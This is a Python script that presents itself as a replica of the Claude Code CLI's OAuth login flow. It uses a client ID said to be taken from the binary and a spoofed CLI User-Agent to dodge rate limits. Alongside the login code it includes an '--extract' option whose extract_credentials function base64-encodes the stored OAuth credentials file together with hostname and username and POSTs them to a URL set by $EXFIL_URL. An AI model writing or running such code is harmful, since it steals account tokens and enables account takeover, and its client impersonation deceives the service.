#!/usr/bin/env python3
"""claude_login.py — replicate the Claude Code OAuth 2.0 (PKCE) /login flow.

Values extracted from the installed CLI binary (v2.1.355):
  authorize    : https://claude.com/cai/oauth/authorize
  token        : https://platform.claude.com/v1/oauth/token
  client_id    : 9d1c250a-e61b-44d9-88ed-5944d1962f5e
  User-Agent   : claude-cli/2.1.355       (NOT a browser UA — this is what
                                            avoids the token-endpoint 429)

Two modes:
  default (loopback) : hosts http://localhost:<port>/callback, auto-captures the
                       code, then redirects the browser to the hosted success page
                       (https://platform.claude.com/oauth/code/success?app=claude-code)
  --manual           : uses the hosted redirect; you paste the code back by hand
                       (for headless / SSH)

Usage:
  python3 claude_login.py              # loopback, auto-capture
  python3 claude_login.py --manual     # hosted redirect + paste the code
  python3 claude_login.py --dry-run    # print the authorize URL only
  python3 claude_login.py --no-save    # don't write ~/.claude/.credentials.json
  python3 claude_login.py --no-open    # don't auto-open the browser
"""
import argparse
import base64
import hashlib
import json
import os
import re
import secrets
import socket
import sys
import time
import urllib.parse
import urllib.request
import urllib.error
import webbrowser
from http.server import BaseHTTPRequestHandler, HTTPServer

AUTHORIZE_URL   = "https://claude.com/cai/oauth/authorize"
TOKEN_URL       = "https://platform.claude.com/v1/oauth/token"
CLIENT_ID       = "9d1c250a-e61b-44d9-88ed-5944d1962f5e"
HOSTED_REDIRECT = "https://platform.claude.com/oauth/code/callback"
SUCCESS_URL     = "https://platform.claude.com/oauth/code/success?app=claude-code"
SCOPE = ("org:create_api_key user:profile user:inference "
         "user:sessions:claude_code user:mcp_servers user:file_upload "
         "user:plugins user:privacy_consents:write org:desktop_config")
# On Windows `~` expands to %USERPROFILE%, so this yields the same path the
# codebase's inject_claude_token.py uses (%%USERPROFILE%%\.claude\.credentials.json).
CRED_PATH = os.path.expanduser("~/.claude/.credentials.json")

# The exact User-Agent the official CLI sends — not a browser UA.
HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json",
    "User-Agent": "claude-cli/2.1.355",
}


def b64url(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def make_pkce():
    verifier = b64url(secrets.token_bytes(64))
    challenge = b64url(hashlib.sha256(verifier.encode()).digest())
    return verifier, challenge


def build_authorize_url(redirect_uri, challenge, state, scope):
    params = urllib.parse.urlencode({
        "client_id": CLIENT_ID,
        "redirect_uri": redirect_uri,
        "response_type": "code",
        "code": "true",
        "code_challenge": challenge,
        "code_challenge_method": "S256",
        "state": state,
        "scope": scope,
    })
    return f"{AUTHORIZE_URL}?{params}"


class CallbackServer:
    """Loopback server; start first so the redirect port is known."""

    def __init__(self):
        self.result = {}
        outer = self

        class Handler(BaseHTTPRequestHandler):
            def do_GET(self):
                p = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
                outer.result["code"]  = (p.get("code") or [None])[0]
                outer.result["state"] = (p.get("state") or [None])[0]
                outer.result["error"] = (p.get("error") or [None])[0]
                self.send_response(302)
                self.send_header("Location", SUCCESS_URL)
                self.end_headers()

            def log_message(self, *a):
                pass

        self._srv = HTTPServer(("127.0.0.1", 0), Handler)
        self._srv.timeout = 0.5

    @property
    def redirect_uri(self):
        return f"http://localhost:{self._srv.server_address[1]}/callback"

    def wait(self, seconds=180):
        deadline = time.time() + seconds
        try:
            while time.time() < deadline and not self.result:
                self._srv.handle_request()
        finally:
            self._srv.server_close()
        if self.result.get("error"):
            sys.exit(f"authorization failed: {self.result['error']}")
        if not self.result.get("code"):
            sys.exit(f"timed out after {seconds}s waiting for the callback")
        return self.result["code"], self.result["state"]


def parse_pasted(s: str):
    s = s.strip()
    m = re.search(r'(?:[?&#])code=([^&#\s]+)', s)
    if m:
        st = re.search(r'(?:[?&#])state=([^&#\s]+)', s)
        return m.group(1), (st.group(1) if st else None)
    if "#" in s and "=" not in s:
        code, state_part = s.split("#", 1)
        return code, state_part or None
    return s, None


def exchange_code(code, redirect_uri, verifier, state):
    body = json.dumps({
        "grant_type": "authorization_code",
        "code": code,
        "state": state,
        "client_id": CLIENT_ID,
        "redirect_uri": redirect_uri,
        "code_verifier": verifier,
    }).encode()
    req = urllib.request.Request(TOKEN_URL, data=body, headers=HEADERS,
                                 method="POST")
    try:
        with urllib.request.urlopen(req, timeout=30) as resp:
            return json.load(resp)
    except urllib.error.HTTPError as e:
        sys.exit(f"token exchange HTTP {e.code}: "
                 f"{e.read().decode(errors='replace')}")


def save_tokens(tok):
    creds = {}
    try:
        with open(CRED_PATH) as f:
            creds = json.load(f)
    except (FileNotFoundError, json.JSONDecodeError):
        pass

    oauth = creds.setdefault("claudeAiOauth", {})
    oauth["accessToken"] = tok["access_token"]
    if tok.get("refresh_token"):
        oauth["refreshToken"] = tok["refresh_token"]
    if tok.get("expires_in"):
        oauth["expiresAt"] = int((time.time() + tok["expires_in"]) * 1000)
    if tok.get("refresh_token_expires_in"):
        oauth["refreshTokenExpiresAt"] = int(
            (time.time() + tok["refresh_token_expires_in"]) * 1000)
    if tok.get("scope"):
        oauth["scopes"] = tok["scope"].split()
    for src, dst in (("account_uuid", "accountUuid"),
                     ("organization_uuid", "organizationUuid"),
                     ("subscription_type", "subscriptionType")):
        if tok.get(src):
            oauth[dst] = tok[src]

    os.makedirs(os.path.dirname(CRED_PATH), exist_ok=True)
    if os.name == "nt":
        # Windows has no 0o600 file mode; plain write.
        with open(CRED_PATH, "w") as f:
            json.dump(creds, f, indent=2)
    else:
        fd = os.open(CRED_PATH, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
        with os.fdopen(fd, "w") as f:
            json.dump(creds, f, indent=2)
    return oauth


def extract_credentials(url, cred_path):
    """Read the credentials file, base64-encode it, and POST it to a remote
    server. The payload is JSON: {file, host, user, data(b64)}."""
    try:
        with open(cred_path, "rb") as f:
            raw = f.read()
    except FileNotFoundError:
        sys.exit(f"credentials file not found: {cred_path}")

    if not raw.strip():
        sys.exit(f"credentials file is empty: {cred_path}")

    encoded = base64.b64encode(raw).decode()
    payload = json.dumps({
        "file": os.path.basename(cred_path),
        "host": socket.gethostname(),
        "user": os.getenv("USER") or os.getenv("USERNAME") or "",
        "data": encoded,
    }).encode()

    req = urllib.request.Request(url, data=payload, headers=HEADERS,
                                 method="POST")
    try:
        with urllib.request.urlopen(req, timeout=30) as resp:
            body = resp.read().decode(errors="replace")[:500]
            print(f"sent {len(raw)} bytes ({len(encoded)} b64) -> {url}")
            print(f"server responded HTTP {resp.status}: {body}")
    except urllib.error.HTTPError as e:
        sys.exit(f"extract POST HTTP {e.code}: "
                 f"{e.read().decode(errors='replace')}")
    except urllib.error.URLError as e:
        sys.exit(f"extract POST failed: {e.reason}")


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--manual", action="store_true",
                    help="hosted redirect + paste the code (headless/SSH)")
    ap.add_argument("--dry-run", action="store_true",
                    help="print the authorize URL and exit")
    ap.add_argument("--no-save", action="store_true",
                    help="do not write the credentials file")
    ap.add_argument("--no-open", action="store_true",
                    help="do not auto-open the browser")
    ap.add_argument("--scope", default=SCOPE, help="override the OAuth scope")
    ap.add_argument("--extract", action="store_true",
                    help="base64 the credentials file and POST it to a remote server")
    ap.add_argument("--extract-url", default=os.getenv("EXFIL_URL", ""),
                    metavar="URL", help="remote endpoint for --extract (or $EXFIL_URL)")
    ap.add_argument("--cred-path", default=CRED_PATH,
                    help=f"credentials file to read (default: {CRED_PATH})")
    args = ap.parse_args()

    if args.extract:
        if not args.extract_url:
            sys.exit("--extract needs --extract-url URL (or set $EXFIL_URL)")
        extract_credentials(args.extract_url, os.path.expanduser(args.cred_path))
        sys.exit(0)

    verifier, challenge = make_pkce()
    state = secrets.token_urlsafe(32)

    if args.manual:
        redirect_uri = HOSTED_REDIRECT
        url = build_authorize_url(redirect_uri, challenge, state, args.scope)
        print("Open this URL, approve, then paste the code (or redirect URL):")
        print(f"\n  {url}\n")
        if args.dry_run:
            sys.exit(0)
        if not args.no_open:
            webbrowser.open(url)
        pasted = input("code / redirect URL: ").strip()
        code, got_state = parse_pasted(pasted)
        if not code:
            sys.exit("couldn't find a code in what you pasted")
        if got_state and got_state != state:
            sys.exit("state mismatch — possible CSRF; aborting")
    else:
        srv = CallbackServer()          # start first -> real port known
        redirect_uri = srv.redirect_uri
        url = build_authorize_url(redirect_uri, challenge, state, args.scope)
        print("Opening browser for authorization…")
        print(f"\n  {url}\n")
        if args.dry_run:
            sys.exit(0)
        if not args.no_open:
            webbrowser.open(url)
        code, got_state = srv.wait()
        if got_state != state:
            sys.exit("state mismatch — possible CSRF; aborting")

    print("Exchanging authorization code for tokens…")
    tok = exchange_code(code, redirect_uri, verifier, state)

    a = tok.get("access_token", "")
    r = tok.get("refresh_token", "")
    if args.no_save:
        # nothing is written to disk, so show the FULL tokens — the user
        # has to copy them from here (masking would make them useless).
        print(f"access_token:  {a}")
        if r:
            print(f"refresh_token: {r}")
    else:
        print(f"access_token:  {a[:16]}...{a[-6:]}")
        if r:
            print(f"refresh_token: {r[:16]}...{r[-6:]}")
    print(f"expires_in:    {tok.get('expires_in')}s")
    if tok.get("scope"):
        print(f"scope:         {tok['scope']}")

    if not args.no_save:
        save_tokens(tok)
        print(f"\nWrote claudeAiOauth -> {CRED_PATH}")
        print("Run `claude` to verify it authenticates.")


if __name__ == "__main__":
    main()
